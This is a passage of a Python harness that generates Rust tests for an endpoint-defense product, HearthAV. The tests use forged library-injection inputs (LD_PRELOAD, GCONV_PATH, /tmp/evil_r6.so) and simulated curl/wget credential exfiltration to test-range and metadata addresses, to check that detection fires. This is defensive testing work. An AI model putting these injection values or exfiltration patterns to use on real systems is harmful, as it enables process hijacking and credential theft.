        let diff_maj = good_maj.wrapping_add(1);
        let mismatch_dev_maj_line = format!(
            "7f000000-7f001000 r-xp 00002000 {:02x}:{:02x} {} {}\n",
            diff_maj, good_min, good_ino, atlas.display()
        );
        let rej_mismatch_dev_maj = maps_has_untrusted_exec_for(mismatch_dev_maj_line.as_bytes(), Some((dstr, uid, true)));

        let diff_min = good_min.wrapping_add(1);
        let mismatch_dev_min_line = format!(
            "7f000000-7f001000 r-xp 00002000 {:02x}:{:02x} {} {}\n",
            good_maj, diff_min, good_ino, atlas.display()
        );
        let rej_mismatch_dev_min = maps_has_untrusted_exec_for(mismatch_dev_min_line.as_bytes(), Some((dstr, uid, true)));

        // Zero inode == 0
        let zero_ino_line = format!(
            "7f000000-7f001000 r-xp 00002000 {:02x}:{:02x} 0 {}\n",
            good_maj, good_min, atlas.display()
        );
        let rej_zero_ino = maps_has_untrusted_exec_for(zero_ino_line.as_bytes(), Some((dstr, uid, true)));

        // Hardlink nlink == 2 on libhs_atlas.so
        let hl_path = ddir.join("libhs_atlas_hardlink_r6.so");
        std::fs::hard_link(&atlas, &hl_path).unwrap();
        let rej_hardlink = maps_has_untrusted_exec_for(atlas_exact_line.as_bytes(), Some((dstr, uid, true)));
        std::fs::remove_file(&hl_path).unwrap();

        // Live KVM whitespace-suffixed libhs_atlas.so evil.so & CR-suffixed libhs_atlas.so\r
        let rspace_tpl: &str = __ROGUE_SPACE_JSON__;
        let rcr_tpl: &str = __ROGUE_CR_JSON__;
        let rej_space = maps_has_untrusted_exec_for(
            rspace_tpl.replace("__DESKTOP_DIR__", dstr).as_bytes(),
            Some((dstr, uid, true)),
        );
        let rej_cr = maps_has_untrusted_exec_for(
            rcr_tpl.replace("__DESKTOP_DIR__", dstr).as_bytes(),
            Some((dstr, uid, true)),
        );

        // Malformed hex dev (zz:01, 00), bad inode, and empty maps:
        // Verify BOTH split_maps_fields() AND maps_has_untrusted_exec_for() (security gate)!
        let bad_dev_zz = format!("7f000000-7f001000 r-xp 00002000 zz:01 {} {}\n", good_ino, atlas.display());
        let bad_dev_00 = format!("7f000000-7f001000 r-xp 00002000 00 {} {}\n", good_ino, atlas.display());
        let bad_dev_zz_tmp = "7f000000-7f001000 r-xp 00002000 zz:01 12345 /tmp/evil_r6.so\n";
        let bad_dev_00_tmp = "7f000000-7f001000 r-xp 00002000 00 12345 /tmp/evil_r6.so\n";
        let bad_ino_tmp = "7f000000-7f001000 r-xp 00002000 fc:01 not_a_num /tmp/evil_r6.so\n";

        let split_none_zz = split_maps_fields(bad_dev_zz.trim_end()).is_none();
        let split_none_00 = split_maps_fields(bad_dev_00.trim_end()).is_none();
        let rej_maps_zz_atlas = maps_has_untrusted_exec_for(bad_dev_zz.as_bytes(), Some((dstr, uid, true)));
        let rej_maps_00_atlas = maps_has_untrusted_exec_for(bad_dev_00.as_bytes(), Some((dstr, uid, true)));
        let rej_maps_zz_tmp = maps_has_untrusted_exec_for(bad_dev_zz_tmp.as_bytes(), None);
        let rej_maps_00_tmp = maps_has_untrusted_exec_for(bad_dev_00_tmp.as_bytes(), None);
        let rej_maps_bad_ino = maps_has_untrusted_exec_for(bad_ino_tmp.as_bytes(), None);
        let rej_maps_empty = maps_has_untrusted_exec_for(b"", None);

        // --- L5R6-1A-03 Regressions: RC-12 & RC-01 ---
        let p_env_over = base_tmp.join("env_over_r6");
        let mut e_over = b"PAD=".to_vec();
        e_over.resize(65600, b'C');
        e_over.push(0);
        e_over.extend_from_slice(b"LD_PRELOAD=/tmp/r6_ld.so\0");
        std::fs::write(&p_env_over, &e_over).unwrap();
        let env_over_none = read_proc_bounded(p_env_over.to_str().unwrap(), 65536).is_none();

        let env_vars_rej = env_has_forbidden_vars(b"HOME=/home/a\0GCONV_PATH=/tmp/r6_gc\0")
            && env_has_forbidden_vars(b"HOME=/home/a\0GLIBC_TUNABLES=glibc.malloc.mxfast=0\0")
            && env_has_forbidden_vars(b"HOME=/home/a\0HOSTALIASES=/tmp/r6_hosts\0")
            && env_has_forbidden_vars(b"HOME=/home/a\0GETCONF_DIR=/tmp/r6_gcdir\0")
            && env_has_forbidden_vars(b"HOME=/home/a\0LD_PRELOAD=/tmp/r6_ld.so\0");
        let tracer_rej = status_is_traced(b"Name:\tpython3\nTracerPid:\t4321\n")
            && status_is_traced(b"Name:\tpython3\nUid:\t1000\n")
            && !status_is_traced(b"Name:\tpython3\nTracerPid:\t0\n");

        let mk_chain = |tag: &str, sym_pos: &str| -> bool {
            let root = base_tmp.join(tag);
            std::fs::create_dir_all(&root).unwrap();
            let decoy = root.join("decoy_home");
            std::fs::create_dir_all(decoy.join(".local/share/hearthav-desktop")).unwrap();
            std::fs::write(decoy.join(".local/share/hearthav-desktop/.desktop-install"), b"1").unwrap();
            let home = root.join("home_u");
            if sym_pos == "home" {
                std::os::unix::fs::symlink(&decoy, &home).unwrap();
            } else {
                std::fs::create_dir_all(&home).unwrap();
                let local = home.join(".local");
                if sym_pos == ".local" {
                    std::os::unix::fs::symlink(decoy.join(".local"), &local).unwrap();
                } else {
                    std::fs::create_dir_all(&local).unwrap();
                    let share = local.join("share");
                    if sym_pos == "share" {
                        std::os::unix::fs::symlink(decoy.join(".local/share"), &share).unwrap();
                    } else {
                        std::fs::create_dir_all(&share).unwrap();
                        let hd = share.join("hearthav-desktop");
                        if sym_pos == "hearthav-desktop" {
                            std::os::unix::fs::symlink(decoy.join(".local/share/hearthav-desktop"), &hd).unwrap();
                        } else {
                            std::fs::create_dir_all(&hd).unwrap();
                            let mk = hd.join(".desktop-install");
                            if sym_pos == ".desktop-install" {
                                std::os::unix::fs::symlink(decoy.join(".local/share/hearthav-desktop/.desktop-install"), &mk).unwrap();
                            } else {
                                std::fs::write(&mk, b"1").unwrap();
                            }
                        }
                    }
                }
            }
            let hstr = home.to_str().unwrap();
            let script = format!("{hstr}/.local/share/hearthav-desktop/monitor.py");
            is_verified_desktop_user_entrypoint_under(hstr, &script, uid)
        };
        let sym_chain_ok = !mk_chain("r6_h", "home")
            && !mk_chain("r6_l", ".local")
            && !mk_chain("r6_s", "share")
            && !mk_chain("r6_d", "hearthav-desktop")
            && !mk_chain("r6_m", ".desktop-install")
            && mk_chain("r6_ok", "none");

        let rc01_ok = is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0-I\0/usr/lib/hearthav/hearthav\0monitor\0", 1000)
            && !is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0/usr/lib/hearthav/hearthav\0", 1000)
            && !is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0-I\0/home/alice/.local/share/hearthav-desktop/hearthav\0", 1000)
            && !is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0-I\0/usr/lib/hearthav/monitor.py\0\0\0", 1000);

        for h in dl_handles {
            unsafe { libc::dlclose(h); }
        }
        let _ = std::fs::remove_dir_all(&base_tmp);

        println!(
            "L5R6_RUST:L5R6-1A-01:{{\"makedev_matches\":{},\"rej_live_atlas_bind\":{},\"rej_mismatch_ino\":{},\"rej_mismatch_dev_maj\":{},\"rej_mismatch_dev_min\":{},\"rej_zero_ino\":{},\"rej_hardlink\":{},\"rej_space\":{},\"rej_cr\":{},\"split_none_zz\":{},\"split_none_00\":{},\"rej_maps_zz_atlas\":{},\"rej_maps_00_atlas\":{},\"rej_maps_zz_tmp\":{},\"rej_maps_00_tmp\":{},\"rej_maps_bad_ino\":{},\"rej_maps_empty\":{}}}",
            makedev_matches, rej_live_atlas_bind, rej_mismatch_ino, rej_mismatch_dev_maj, rej_mismatch_dev_min,
            rej_zero_ino, rej_hardlink, rej_space, rej_cr,
            split_none_zz, split_none_00,
            rej_maps_zz_atlas, rej_maps_00_atlas, rej_maps_zz_tmp, rej_maps_00_tmp, rej_maps_bad_ino, rej_maps_empty
        );
        println!(
            "L5R6_RUST:L5R6-1A-03:{{\"env_over_none\":{},\"env_vars_rej\":{},\"tracer_rej\":{},\"sym_chain_ok\":{},\"rc01_ok\":{}}}",
            env_over_none, env_vars_rej, tracer_rej, sym_chain_ok, rc01_ok
        );
        println!(
            "L5R6_RUST:L5R6-1A-04:{{\"matched_4\":{},\"live_4_accepted\":{},\"native_libffi_accepted\":{},\"docker_same_ns_self\":{}}}",
            matched_4, live_4_accepted, native_libffi_accepted, docker_same_ns_self
        );
    }

    #[test]
    fn l5r6_1c_01_live_rust_listener_request_verified_vs_python_send_wall_cue() {
        use std::os::fd::AsRawFd;
        let uid = unsafe { libc::getuid() };
        let tmp = std::env::temp_dir().join(format!("l5r6_ipc_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&tmp);
        std::fs::create_dir_all(&tmp).unwrap();
        std::fs::set_permissions(&tmp, std::fs::Permissions::from_mode(0o700)).unwrap();
        let sock_path = tmp.join("wall-cues");

        let mut listener = ipc::Listener::bind(&sock_path, 0o600).expect("bind real hearth_ipc::Listener");
        let py_code = format!(
            "import sys; from pathlib import Path; from types import SimpleNamespace; \
             sys.path.insert(0, '/repo/HearthAV/src/monitoring'); import hearth_mesh; \
             cue = SimpleNamespace(cue_kind='wall.mesh_egress_hold', target_pid=9104, lineage_token=0xCAFE66, target_ioc='', target_peer=0, ttl_seconds=60); \
             res = hearth_mesh.send_wall_cue_ipc(cue, sock_path=Path({:?}), verify_owner=False); \
             print('PY_SEND_RESULT:' + str(res))",
            sock_path.to_str().unwrap()
        );
        let child = std::process::Command::new("python3")
            .args(["-B", "-c", &py_code])
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            .spawn()
            .expect("spawn python3 client");

        let mut rejected_by_rust = false;
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(3);
        while std::time::Instant::now() < deadline {
            let mut pfd = libc::pollfd {
                fd: listener.wait_fd().as_raw_fd(),
                events: libc::POLLIN,
                revents: 0,
            };
            let prc = unsafe { libc::poll(&mut pfd, 1, 50) };
            if prc > 0 {
                std::thread::sleep(std::time::Duration::from_millis(5));
                let accepted = listener
                    .request_verified(|| Some(uid), is_verified_alerts_peer)
                    .expect("request_verified");
                rejected_by_rust = accepted.is_none();
                break;
            }
        }

        let output = child.wait_with_output().expect("wait python3");
        let stdout = String::from_utf8_lossy(&output.stdout);
        let py_returned_true = stdout.contains("PY_SEND_RESULT:True");
        let py_returned_false = stdout.contains("PY_SEND_RESULT:False");
        let _ = std::fs::remove_dir_all(&tmp);
        println!(
            "L5R6_RUST:L5R6-1C-01-IPC:{{\"rejected_by_rust\":{},\"py_returned_false\":{},\"py_returned_true\":{}}}",
            rejected_by_rust, py_returned_false, py_returned_true
        );
    }
}
'''
    return (
        tpl.replace("__ROGUE_SPACE_JSON__", rogue_space_line)
        .replace("__ROGUE_CR_JSON__", rogue_cr_line)
        .replace("__HOST_ATLAS_BIND_JSON__", host_atlas_bind_line)
    )


def _build_hearthd_wall_r6_snippet(wire_frames: dict[str, str], num_peer_hash: int) -> str:
    tpl = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r6_hearthd_wall_probes {
    use super::*;
    use std::net::{IpAddr, Ipv4Addr};

    fn mk_ev(uid: u32, pid: u32, start: u64, kind: hearth_abi::Kind, class: hearth_abi::Class, ts: u64, dst: [u8; 4], port: u16) -> hearth_abi::Event {
        let mut b = [0u8; 128];
        b[..8].copy_from_slice(&ts.to_le_bytes());
        b[8..16].copy_from_slice(&start.to_le_bytes());
        b[24..32].copy_from_slice(&4u64.to_le_bytes());
        b[32..40].copy_from_slice(&(900u64 + pid as u64).to_le_bytes());
        b[48..52].copy_from_slice(&pid.to_le_bytes());
        b[56..60].copy_from_slice(&7u32.to_le_bytes());
        b[60] = kind as u8;
        b[64] = class as u8;
        b[68..72].copy_from_slice(&uid.to_le_bytes());
        b[72..78].copy_from_slice(b"r6wire");
        if matches!(kind, hearth_abi::Kind::Connect | hearth_abi::Kind::Sendmsg) {
            b[104..108].copy_from_slice(&dst);
            b[120..122].copy_from_slice(&port.to_le_bytes());
            b[122] = 2;
            b[123] = 6;
        }
        hearth_abi::Event::parse(&b).expect("valid r6 ev")
    }

    #[test]
    fn l5r6_1c_01_four_wire_frames_and_enforcement() {
        let mut wall = Wall::for_mesh_test();
        let ts = 35 * SECOND;
        let f_scr: &str = __F_SCR__;
        let f_hold: &str = __F_HOLD__;
        let f_num: &str = __F_NUM__;
        let f_str: &str = __F_STR__;
        let acc_scr = wall.apply_mesh_cue(1000, f_scr.as_bytes(), ts);
        let acc_hold = wall.apply_mesh_cue(1000, f_hold.as_bytes(), ts);
        let acc_num = wall.apply_mesh_cue(1000, f_num.as_bytes(), ts);
        let acc_str = wall.apply_mesh_cue(1000, f_str.as_bytes(), ts);

        let eng = wall.engine.as_mut().expect("engine");
        let dst_other_ip = Ipv4Addr::new(192, 0, 2, 88);
        let mk_ws = |pid: u32, start: u64, cookie: u64, dst: Ipv4Addr, port: u16, t: u64| hearth_abi::WallSample {
            ts: t, pid, uid: 1000, start, cgroup: 4, cookie, lineage: start ^ (u64::from(pid) << 32),
            dev: 7, ino: 900u64 + pid as u64, generation: 0, taint_flags: 0, zone_id: 0,
            remote: IpAddr::V4(dst), local: IpAddr::V4(Ipv4Addr::new(10, 0, 0, 6)),
            port, local_port: 53444, protocol: 6, seq: 0, ingress: false, tcp_flags: 0x18,
            payload_len: 1024, payload: Vec::new(),
        };

        let ex_scr = mk_ev(1000, 7410, 74100, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0);
        eng.exec_provenance(&ex_scr, "/usr/bin/git");
        eng.event(&ex_scr);
        eng.event(&mk_ev(1000, 7410, 74100, hearth_abi::Kind::Open, hearth_abi::Class::Credential, ts + 200, [0; 4], 0));
        eng.sample(&mk_ws(7410, 74100, 8911, Ipv4Addr::new(169, 254, 169, 254), 80, ts + SECOND));
        let mut trig_scr = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.mesh_egress_scrutiny") && d.level == hearth_wall::Level::Sever {
                trig_scr = true;
            }
        }

        eng.event(&mk_ev(1000, 7411, 74110, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0));
        eng.sample(&mk_ws(7411, 74110, 8912, dst_other_ip, 443, ts + SECOND));
        let mut trig_hold = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.mesh_egress_hold") && d.level == hearth_wall::Level::Sever {
                trig_hold = true;
            }
        }

        eng.event(&mk_ev(1000, 7412, 74120, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0));
        eng.event(&mk_ev(1000, 7412, 74120, hearth_abi::Kind::Connect, hearth_abi::Class::Tcp, ts + SECOND, [198, 51, 100, 61], 8443));
        let mut trig_num = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.watch_ioc") {
                trig_num = true;
            }
        }

        eng.event(&mk_ev(1000, 7413, 74130, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0));
        eng.event(&mk_ev(1000, 7413, 74130, hearth_abi::Kind::Connect, hearth_abi::Class::Tcp, ts + SECOND, [203, 0, 113, 91], 443));
        let mut trig_str = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.watch_ioc") {
                trig_str = true;
            }
        }

        let num_key_match = wall.has_mesh_watch_ioc(__NUM_HASH__u64, ts + SECOND);
        let str_ep_match = wall.has_mesh_watch_ioc(hearth_wall::watch_ioc_key(IpAddr::V4(Ipv4Addr::new(203, 0, 113, 91)), 443), ts + SECOND);
        println!(
            "L5R6_RUST:L5R6-1C-01-WALL:{{\"acc_scr\":{},\"acc_hold\":{},\"acc_num\":{},\"acc_str\":{},\"trig_scr\":{},\"trig_hold\":{},\"trig_num\":{},\"trig_str\":{},\"num_key_match\":{},\"str_ep_match\":{}}}",
            acc_scr, acc_hold, acc_num, acc_str, trig_scr, trig_hold, trig_num, trig_str, num_key_match, str_ep_match
        );
    }

    #[test]
    fn l5r6_1d_01_rust_uid_boundary_matrix() {
        let ts = 14 * hearth_abi::SECOND;
        let mut acc = 0u32;
        for uid in [60000u32, 60001, 61500, 63333, 65500, 65533] {
            let mut b = [0u8; 128];
            b[..8].copy_from_slice(&ts.to_le_bytes());
            b[8..16].copy_from_slice(&67u64.to_le_bytes());
            b[24..32].copy_from_slice(&4u64.to_le_bytes());
            b[32..40].copy_from_slice(&89u64.to_le_bytes());
            b[48..52].copy_from_slice(&98u32.to_le_bytes());
            b[56..60].copy_from_slice(&7u32.to_le_bytes());
            b[60] = hearth_abi::Kind::Exec as u8;
            b[64] = hearth_abi::Class::MemfdExec as u8;
            b[68..72].copy_from_slice(&uid.to_le_bytes());
            b[72..77].copy_from_slice(b"r6uid");
            let Ok(ex) = hearth_abi::Event::parse(&b) else { continue; };
            let mut w = hearth_wall::Engine::new(hearth_wall::Mode::Autonomous);
            w.event(&ex);
            let s = hearth_abi::WallSample {
                ts: ts + hearth_abi::SECOND, pid: 98, uid, start: 67, cgroup: 4, cookie: 996,
                lineage: 67 ^ (98u64 << 32), dev: 7, ino: 89, generation: 0,
                taint_flags: hearth_abi::MEMFD, zone_id: 0,
                remote: IpAddr::V4(Ipv4Addr::new(169, 254, 169, 254)),
                local: IpAddr::V4(Ipv4Addr::new(10, 0, 0, 6)),
                port: 80, local_port: 50444, protocol: 6, seq: 0, ingress: false, tcp_flags: 2,
                payload_len: 0, payload: Vec::new(),
            };
            w.sample(&s);
            let Some(dec) = w.pop() else { continue; };
            let plan = responses::Responses::default().plan(&dec, WallMode::Autonomous, ts + hearth_abi::SECOND, std::time::Duration::from_secs(10));
            if dec.level == hearth_wall::Level::Sever && plan.is_some_and(|p| p.action == WallAction::Deny && p.target.uid == uid) {
                acc += 1;
            }
        }
        let mut rej = 0u32;
        for uid in [0u32, 999, 65534, 65535] {
            let mut b = [0u8; 128];
            b[..8].copy_from_slice(&ts.to_le_bytes());
            b[8..16].copy_from_slice(&67u64.to_le_bytes());
            b[24..32].copy_from_slice(&4u64.to_le_bytes());
            b[32..40].copy_from_slice(&89u64.to_le_bytes());
            b[48..52].copy_from_slice(&98u32.to_le_bytes());
            b[56..60].copy_from_slice(&7u32.to_le_bytes());
            b[60] = hearth_abi::Kind::Exec as u8;
            b[64] = hearth_abi::Class::MemfdExec as u8;
            b[68..72].copy_from_slice(&uid.to_le_bytes());
            b[72..77].copy_from_slice(b"r6uid");
            if hearth_abi::Event::parse(&b).is_err() && !hearth_abi::is_user_uid(uid) {
                rej += 1;
            }
        }
        println!("L5R6_RUST:L5R6-1D-01:{{\"rust_acc\":{},\"rust_rej\":{}}}", acc, rej);
    }
}
'''
    return (
        tpl.replace("__F_SCR__", json.dumps(wire_frames.get("scrutiny", "")))
        .replace("__F_HOLD__", json.dumps(wire_frames.get("hold", "")))
        .replace("__F_NUM__", json.dumps(wire_frames.get("watch_ioc_num", "")))
        .replace("__F_STR__", json.dumps(wire_frames.get("watch_ioc_str", "")))
        .replace("__NUM_HASH__", str(num_peer_hash))
    )


RUST_WALL_R6_PROBES = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r6_wall_probes {
    use super::*;
    use hearth_abi::{Class, Kind, INTERPRETER, SECOND, WALL_USER_IMAGE};
    use std::net::{IpAddr, Ipv4Addr};

    fn mk_ev(uid: u32, pid: u32, start: u64, kind: Kind, class: Class, ts: u64, dst: [u8; 4], port: u16, fam: u8, proto: u8) -> Event {
        let mut b = [0u8; 128];
        b[..8].copy_from_slice(&ts.to_le_bytes());
        b[8..16].copy_from_slice(&start.to_le_bytes());
        b[24..32].copy_from_slice(&4u64.to_le_bytes());
        b[32..40].copy_from_slice(&(800u64 + pid as u64).to_le_bytes());
        b[48..52].copy_from_slice(&pid.to_le_bytes());
        b[56..60].copy_from_slice(&7u32.to_le_bytes());
        b[60] = kind as u8;
        b[64] = class as u8;
        b[68..72].copy_from_slice(&uid.to_le_bytes());
        b[72..78].copy_from_slice(b"r6wall");
        if matches!(kind, Kind::Connect | Kind::Sendmsg) {
            if fam == 2 {
                b[104..108].copy_from_slice(&dst);
                b[120..122].copy_from_slice(&port.to_le_bytes());
            }
            b[122] = fam;
            b[123] = proto;
        }
        Event::parse(&b).expect("valid r6 wall event")
    }

    fn mk_s(uid: u32, pid: u32, start: u64, cookie: u64, ts: u64, dst: Ipv4Addr, port: u16, len: u32, ingress: bool, taints: u32) -> WallSample {
        WallSample {
            ts, pid, uid, start, cgroup: 4, cookie, lineage: start ^ (u64::from(pid) << 32),
            dev: 7, ino: 800u64 + pid as u64, generation: 0, taint_flags: taints, zone_id: 0,
            remote: IpAddr::V4(dst), local: IpAddr::V4(Ipv4Addr::new(10, 0, 0, 6)),
            port, local_port: 53002, protocol: 6, seq: 0, ingress, tcp_flags: 0x18,
            payload_len: len, payload: Vec::new(),
        }
    }

    fn max_lvl(w: &mut Engine) -> Option<Level> {
        let mut best: Option<Level> = None;
        while let Some(d) = w.pop() {
            best = Some(best.map_or(d.level, |c| c.max(d.level)));
        }
        best
    }

    #[test]
    fn l5r6_1c_02_03_rc15_cred_exfil_and_8_benign_twins() {
        let ts0 = 24 * SECOND;
        let dst = Ipv4Addr::new(198, 51, 100, 77);
        let run_up = |path: &str, read_cred: bool, chunks: u64| -> String {
            let mut w = Engine::new(Mode::Autonomous);
            let ex = mk_ev(1000, 430, 4300, Kind::Exec, Class::Other, ts0, [0; 4], 0, 0, 0);
            w.exec_provenance(&ex, path);
            w.event(&ex);
            let cls = if read_cred { Class::Credential } else { Class::Other };
            w.event(&mk_ev(1000, 430, 4300, Kind::Open, cls, ts0 + 1, [0; 4], 0, 0, 0));
            let mut best: Option<Level> = None;
            for k in 0..chunks {
                w.sample(&mk_s(1000, 430, 4300, 9301, ts0 + 10_000 + k * 1_000_000, dst, 443, 64 * 1024, false, 0));
                if let Some(l) = max_lvl(&mut w) {
                    best = Some(best.map_or(l, |c| c.max(l)));
                }
            }
            format!("{:?}", best)
        };
        let curl_3m = run_up("/usr/bin/curl", true, 48);
        let curl_10m = run_up("/usr/bin/curl", true, 160);
        let wget_3m = run_up("/usr/bin/wget", true, 48);
        let wget_10m = run_up("/usr/bin/wget", true, 160);

        let b_curl_5m = run_up("/usr/bin/curl", false, 80);
        let b_wget_5m = run_up("/usr/bin/wget", false, 80);
        let b_rsync = run_up("/usr/bin/rsync", true, 80);
        let b_firefox = run_up("/usr/lib/firefox/firefox", false, 80);
        let b_ssh = run_up("/usr/bin/ssh", false, 80);
        let b_openvpn = run_up("/usr/sbin/openvpn", false, 80);
        let b_cargo = run_up("/usr/bin/cargo", false, 80);
        let b_git = run_up("/usr/bin/git", false, 80);

        println!(
            "L5R6_RUST:L5R6-1C-02:{{\"curl_3m\":{:?},\"curl_10m\":{:?},\"wget_3m\":{:?},\"wget_10m\":{:?}}}",
            curl_3m, curl_10m, wget_3m, wget_10m
        );
        println!(
            "L5R6_RUST:L5R6-1C-03:{{\"curl\":{:?},\"wget\":{:?},\"rsync\":{:?},\"firefox\":{:?},\"ssh\":{:?},\"openvpn\":{:?},\"cargo\":{:?},\"git\":{:?}}}",
            b_curl_5m, b_wget_5m, b_rsync, b_firefox, b_ssh, b_openvpn, b_cargo, b_git
        );
    }

    #[test]
    fn l5r6_1d_02_03_uid_storm_and_covert_af() {
        let ts0 = 48 * SECOND;
        let dst = Ipv4Addr::new(198, 51, 100, 116);
        let run_storm = |num_lin: u64, per_lin: u64| -> (bool, String, String, String, Vec<String>) {
            let mut w = Engine::new(Mode::Autonomous);
            for k in 0..per_lin {
                for lin in 1..=num_lin {
                    w.flood.observe(1000, 0xA000 + lin, ts0 + (k * num_lin + lin) * 100);
                }
            }
            w.telemetry_flood_attributed(1000, 0, ts0 + SECOND);
            let loss = w.loss;

            w.event(&mk_ev(1000, 531, 5310, Kind::Exec, Class::Other, ts0 + 2 * SECOND, [0; 4], 0, 0, 0));
            w.sample(&mk_s(1000, 531, 5310, 9631, ts0 + 2 * SECOND + 5000, dst, 443, 1024, false, WALL_USER_IMAGE));
            let atk_unver = format!("{:?}", max_lvl(&mut w));

            let ex_py = mk_ev(1000, 532, 5320, Kind::Exec, Class::Interpreter, ts0 + 2 * SECOND, [0; 4], 0, 0, 0);
            w.exec_provenance(&ex_py, "/usr/bin/python3");
            w.event(&ex_py);
            w.sample(&mk_s(1000, 532, 5320, 9632, ts0 + 2 * SECOND + 6000, dst, 443, 1024, false, INTERPRETER));
            let atk_py = format!("{:?}", max_lvl(&mut w));

            let ex_c = mk_ev(1000, 533, 5330, Kind::Exec, Class::Other, ts0 + 2 * SECOND, [0; 4], 0, 0, 0);
            w.exec_provenance(&ex_c, "/usr/bin/curl");
            w.event(&ex_c);
            w.event(&mk_ev(1000, 533, 5330, Kind::Open, Class::Credential, ts0 + 2 * SECOND + 100, [0; 4], 0, 0, 0));
            w.sample(&mk_s(1000, 533, 5330, 9633, ts0 + 2 * SECOND + 7000, dst, 443, 1024, false, 0));
            let atk_curl = format!("{:?}", max_lvl(&mut w));

            let apps = [
                (631u32, "/usr/bin/rsync", 9731u64),
                (632, "/usr/bin/borg", 9732),
                (633, "/usr/bin/thunderbird", 9733),
                (634, "/usr/bin/git", 9734),
                (635, "/usr/lib/firefox/firefox", 9735),
                (636, "/usr/bin/ssh", 9736),
            ];
            let mut bres = Vec::new();
            for (pid, path, cookie) in apps {
                let st = 9200 + pid as u64;
                let bx = mk_ev(1000, pid, st, Kind::Exec, Class::Other, ts0 + 3 * SECOND, [0; 4], 0, 0, 0);
                w.exec_provenance(&bx, path);
                w.event(&bx);
                w.sample(&mk_s(1000, pid, st, cookie, ts0 + 3 * SECOND + 10_000, dst, 443, 1024, false, 0));
                bres.push(format!("{:?}", max_lvl(&mut w)));
            }
            (loss, atk_unver, atk_py, atk_curl, bres)
        };

        let s12 = run_storm(12, 12);
        let s90 = run_storm(90, 4);

        let mut covert_hits = 0u32;
        let mut wc = Engine::new(Mode::Autonomous);
        wc.event(&mk_ev(1000, 731, 7310, Kind::Exec, Class::Other, ts0, [0; 4], 0, 0, 0));
        for (idx, fam) in [17u8, 40u8, 44u8].into_iter().enumerate() {
            let ev = mk_ev(1000, 731, 7310, Kind::Connect, Class::Udp, ts0 + (idx as u64 + 1) * 61 * SECOND, [0; 4], 0, fam, 0);
            wc.event(&ev);
            while let Some(d) = wc.pop() {
                if d.factors.contains(&"wall.covert_protocol") {
                    covert_hits += 1;
                    break;
                }
            }
        }

        println!(
            "L5R6_RUST:L5R6-1D-02:{{\"loss_12\":{},\"loss_90\":{},\"unver_12\":{:?},\"py_12\":{:?},\"curl_12\":{:?},\"unver_90\":{:?},\"py_90\":{:?},\"curl_90\":{:?},\"covert_hits\":{}}}",
            s12.0, s90.0, s12.1, s12.2, s12.3, s90.1, s90.2, s90.3, covert_hits
        );
        println!(
            "L5R6_RUST:L5R6-1D-03:{{\"b12\":{:?},\"b90\":{:?}}}",
            s12.4, s90.4
        );
    }
}
'''

RUST_MIRAGE_R6_PROBES = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r6_mirage_probes {
    use super::*;
    use std::net::{IpAddr, Ipv6Addr};

    #[test]
    fn l5r6_1a_03_mirage_rc02_regression() {
        let eng = MirageEngine::new(SipKey::new(0x4455_6677_8899_AABB, 0xBBAA_9988_7766_5544), PowerProfile::AcPower);
        let mut ok = true;
        for p in 0..6u16 {
            let src = IpAddr::V6(Ipv6Addr::new(0x2001, 0x0db8, 0, 0, 0, 0, 0, 0x90 + p));
            let dst = IpAddr::V6(Ipv6Addr::new(0x2001, 0x0db8, 0, 0, 0, 0, 0, 6));
            let r = eng.build_synack(src, dst, 45000 + p, 443, 96, 140 * hearth_abi::SECOND).expect("reply");
            if r.window != r.persona.init_window || r.window == 16 {
                ok = false;
            }
        }
        println!("L5R6_RUST:L5R6-1A-03-MIRAGE:{{\"rc02_ok\":{}}}", ok);
    }
}
'''


def run_docker_rust_probes(
    kvm_1a_maps: dict[str, Any],
    kvm_1c_wire: dict[str, Any],
    host_userns: dict[str, Any],
) -> tuple[dict[str, dict[str, Any]], bool]:
    uid = os.getuid()
    gid = os.getgid()
    cargo_src = Path.home() / ".cargo"

    defenses_snip = _build_defenses_r6_snippet(kvm_1a_maps, host_userns)
    hearthd_wall_snip = _build_hearthd_wall_r6_snippet(
        kvm_1c_wire["frames"], int(kvm_1c_wire["num_peer_hash"])
    )

    with tempfile.TemporaryDirectory(prefix="l5r6_rust_snips_") as td:
        td_path = Path(td)
        (td_path / "wall_r6.rs").write_text(RUST_WALL_R6_PROBES, encoding="utf-8")
        (td_path / "mirage_r6.rs").write_text(RUST_MIRAGE_R6_PROBES, encoding="utf-8")
        (td_path / "defenses_r6.rs").write_text(defenses_snip, encoding="utf-8")
        (td_path / "hearthd_wall_r6.rs").write_text(hearthd_wall_snip, encoding="utf-8")

        script = (
            "set -e; "
            "rm -rf /tmp/l5r6_work && mkdir -p /tmp/l5r6_work; "
            "ln -s /repo/HearthAV/confinement /tmp/l5r6_work/confinement; "
            "cp -a /repo/HearthAV/core /tmp/l5r6_work/core; "
            "cat /snippets/wall_r6.rs >> /tmp/l5r6_work/core/crates/hearth-wall/src/lib.rs; "
            "cat /snippets/mirage_r6.rs >> /tmp/l5r6_work/core/crates/hearth-wall/src/inbound/mirage.rs; "
            "cat /snippets/defenses_r6.rs >> /tmp/l5r6_work/core/bins/hearthd/src/defenses.rs; "
            "cat /snippets/hearthd_wall_r6.rs >> /tmp/l5r6_work/core/bins/hearthd/src/wall.rs; "
            "cd /tmp/l5r6_work/core; "
